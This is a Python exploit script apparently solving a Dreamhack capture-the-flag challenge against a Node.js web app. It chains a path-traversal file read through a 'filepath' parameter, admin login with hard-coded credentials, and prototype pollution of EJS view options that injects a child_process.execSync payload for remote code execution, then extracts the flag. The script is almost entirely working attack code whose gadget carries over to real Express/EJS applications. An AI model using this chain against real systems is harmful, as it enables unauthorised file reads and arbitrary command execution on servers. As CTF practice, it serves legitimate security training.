import requests
import re

url = 'http://host3.dreamhack.games:12028/'
s = requests.Session()

# lfi
def lfi(path):
    res = s.get(f'{url}/v2/notice', params={
        'filepath': path
    })

    return res.json()['message']

# print(lfi('../../proc/self/cmdline'))
# print(lfi('../../app/dist/index.js'))
# print(lfi('../../app/package.json'))

# prototype pollution
def pollute(key, value):
    res = s.post(f'{url}/v1/modify_letter', data={
        'userId': 'admin',
        'pw': 'realadmin',
        'key': key,
        'value': value
    })

    assert res.status_code == 200
    print(f"> Polluted {key} -> {value}")

cmd = "grep -rlF 'null{' /app 2>/dev/null | xargs cat"
payload = f"1; return process.mainModule.require('child_process').execSync(`{cmd}`).toString()"

pollute('__proto__.settings[view options].client', 1)
pollute('__proto__.settings[view options].escapeFunction', payload)

# trigger rce
res = s.get(url)

flag = re.findall(r'null{.+?}', res.text)[0].strip()
print("Flag:", flag)